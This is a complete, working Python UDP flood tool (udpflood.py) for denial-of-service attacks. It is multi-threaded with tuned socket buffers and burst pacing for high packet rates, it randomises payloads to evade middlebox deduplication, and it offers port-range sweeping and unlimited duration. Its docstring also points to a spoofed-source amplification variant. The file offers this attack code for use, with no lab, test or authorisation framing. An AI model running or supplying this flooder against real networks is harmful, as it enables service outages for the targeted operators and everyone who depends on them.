#!/usr/bin/env python3
"""
udpflood.py - multi-threaded UDP datagram flood (volumetric / L3-L4).

Build: nothing. Pure stdlib, runs on the bundled python.
Run:   python udpflood.py -t 10.0.0.5 -p 53 --threads 8 --pps 200000 --size 1400

Design notes (why it looks like this):
  * One socket per thread. A single UDP socket serialises inside the kernel
    send path; 8 sockets on 8 cores is roughly 8x the pps ceiling.
  * Payload variants are prebuilt once, then one is picked per packet. Calling
    os.urandom() per packet costs ~2us and caps you at ~300k pps per thread.
  * Pacing is burst-then-sleep ("token bucket by batch"), not per-packet sleep.
    Per-packet time.sleep() is far too coarse on Windows (15.6ms timer); a
    100-packet burst then a computed sleep holds a target pps within ~5%.
  * SO_SNDBUF is raised to keep the kernel queue deep; without it sendto()
    starts returning WSAEWOULDBLOCK under load and your pps collapses.
  * sendto() on a connected UDP socket skips the route lookup per call; we
    connect() when the target is a single IP:port and fall back to sendto()
    when --port-range is used.

Windows specifics:
  * A process can send at line rate from one host; the bottleneck is usually
    the NIC offload + switch policer, not Python.
  * Spoofed source address (reflection/amplification) needs a raw socket and
    is blocked for non-admin on Vista+. Use amp_linux.c for that path.
"""

import argparse
import os
import random
import socket
import struct
import sys
import threading
import time

# ----------------------------------------------------------------------------
# shared counters
# ----------------------------------------------------------------------------


class Stats:
    def __init__(self):
        self.lock = threading.Lock()
        self.pkts = 0
        self.bytes = 0
        self.errors = 0
        self.stop = threading.Event()

    def add(self, n, b):
        with self.lock:
            self.pkts += n
            self.bytes += b

    def err(self, n=1):
        with self.lock:
            self.errors += n

    def snapshot(self):
        with self.lock:
            return self.pkts, self.bytes, self.errors


def human(n):
    for unit in ("", "K", "M", "G", "T"):
        if abs(n) < 1000.0:
            return f"{n:3.1f}{unit}"
        n /= 1000.0
    return f"{n:.1f}P"


# ----------------------------------------------------------------------------
# payload builders
# ----------------------------------------------------------------------------

def build_payloads(size, count, seed):
    """Prebuild `count` distinct random payloads of `size` bytes.

    Distinct payloads matter: some middleboxes hash the first 64 bytes and
    dedupe; identical datagrams get dropped at a much higher rate.
    """
    rng = random.Random(seed)
    out = []
    for _ in range(count):
        # urandom is one syscall per variant; fine at build time only.
        body = os.urandom(max(0, size - 8))
        out.append(struct.pack("<II", rng.getrandbits(32), rng.getrandbits(32)) + body)
    return out


# ----------------------------------------------------------------------------
# worker
# ----------------------------------------------------------------------------

def worker(tid, args, stats, payloads, port_list):
    rng = random.Random(args.seed + tid * 7919)
    fam = socket.AF_INET6 if ":" in args.target else socket.AF_INET
    s = socket.socket(fam, socket.SOCK_DGRAM)
    try:
        s.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, args.sndbuf)
    except OSError:
        pass
    try:
        s.setblocking(False)
    except OSError:
        pass

    connected = False
    if len(port_list) == 1:
        try:
            s.connect((args.target, port_list[0]))
            connected = True
        except OSError:
            connected = False

    pps_per_thread = max(1, args.pps // max(1, args.threads))
    burst = max(1, min(pps_per_thread // 20, 500))  # ~20 wakeups/sec
    interval = burst / float(pps_per_thread)        # seconds per burst
    next_t = time.perf_counter()
    local_pkts = 0
    local_bytes = 0
    flush_every = 4096

    def flush():
        nonlocal local_pkts, local_bytes
        if local_pkts:
            stats.add(local_pkts, local_bytes)
            local_pkts = 0
            local_bytes = 0

    while not stats.stop.is_set():
        now = time.perf_counter()
        if now < next_t:
            # sleep the remainder of the current slot
            time.sleep(next_t - now)
        target_t = next_t + interval
        sent = 0
        for _ in range(burst):
            if stats.stop.is_set():
                break
            data = payloads[rng.randrange(len(payloads))]
            port = port_list[rng.randrange(len(port_list))]
            try:
                if connected:
                    s.send(data)
                else:
                    s.sendto(data, (args.target, port))
                local_pkts += 1
                local_bytes += len(data)
                sent += 1
            except BlockingIOError:
                # kernel queue full -> tiny yield, do not count against budget
                time.sleep(0.0002)
                break
            except OSError:
                stats.err()
        flush()
        if sent == 0 and not stats.stop.is_set():
            time.sleep(0.001)
        next_t = target_t
        # if we fell far behind (GC / scheduler), resync instead of bursting
        if time.perf_counter() - next_t > interval * 4:
            next_t = time.perf_counter()
    flush()
    try:
        s.close()
    except OSError:
        pass


# ----------------------------------------------------------------------------
# main
# ----------------------------------------------------------------------------

def main(argv=None):
    ap = argparse.ArgumentParser(description="UDP datagram flood")
    ap.add_argument("-t", "--target", required=True, help="target IPv4/IPv6")
    ap.add_argument("-p", "--port", type=int, default=80, help="target port")
    ap.add_argument("--port-range", default=None, help="e.g. 1-1024 (sweep)")
    ap.add_argument("--threads", type=int, default=8)
    ap.add_argument("--pps", type=int, default=50000, help="total packets/sec target")
    ap.add_argument("--size", type=int, default=1200, help="payload bytes")
    ap.add_argument("--duration", type=int, default=30, help="seconds (0 = forever)")
    ap.add_argument("--variants", type=int, default=64)
    ap.add_argument("--sndbuf", type=int, default=4 * 1024 * 1024)
    ap.add_argument("--seed", type=int, default=int(time.time()))
    args = ap.parse_args(argv)

    if args.port_range:
        lo, _, hi = args.port_range.partition("-")
        lo = int(lo)
        hi = int(hi) if hi else lo
        ports = list(range(max(1, lo), min(65535, hi) + 1))
        if len(ports) > 65535:
            ports = ports[:65535]
    else:
        ports = [args.port]
    if args.size < 8:
        ap.error("--size must be >= 8")

    payloads = build_payloads(args.size, args.variants, args.seed)
    stats = Stats()

    print(f"[*] target     {args.target} ports={ports[0]}..{ports[-1]} ({len(ports)})")
    print(f"[*] threads    {args.threads}")
    print(f"[*] payload    {args.size}B x {args.variants} variants")
    print(f"[*] rate       {args.pps} pps total (~{args.pps * args.size * 8 / 1e6:.1f} Mbps)")
    print("[*] ctrl-c to stop\n")

    threads = [
        threading.Thread(target=worker, args=(i, args, stats, payloads, ports), daemon=True)
        for i in range(args.threads)
    ]
    t0 = time.perf_counter()
    for th in threads:
        th.start()

    def monitor():
        last_p = last_b = 0
        last_t = t0
        header = f"{'elapsed':>8} {'pps':>10} {'Mbps':>9} {'total':>12} {'err':>8}"
        print(header)
        print("-" * len(header))
        while not stats.stop.is_set():
            time.sleep(1.0)
            now = time.perf_counter()
            p, b, e = stats.snapshot()
            dt = now - last_t
            print(
                f"{now - t0:8.1f} {human((p - last_p) / dt):>10} "
                f"{(b - last_b) * 8 / dt / 1e6:9.2f} {human(p):>12} {e:8d}"
            )
            last_p, last_b, last_t = p, b, now

    mon = threading.Thread(target=monitor, daemon=True)
    mon.start()

    try:
        if args.duration:
            time.sleep(args.duration)
        else:
            while True:
                time.sleep(0.5)
    except KeyboardInterrupt:
        pass
    finally:
        stats.stop.set()
        time.sleep(0.3)

    p, b, e = stats.snapshot()
    dt = max(1e-9, time.perf_counter() - t0)
    print(f"\n[=] sent {p:,} datagrams / {b:,} bytes in {dt:.1f}s")
    print(f"[=] avg {p / dt:,.0f} pps, {b * 8 / dt / 1e6:.2f} Mbps, {e} send errors")
    return 0


if __name__ == "__main__":
    sys.exit(main())
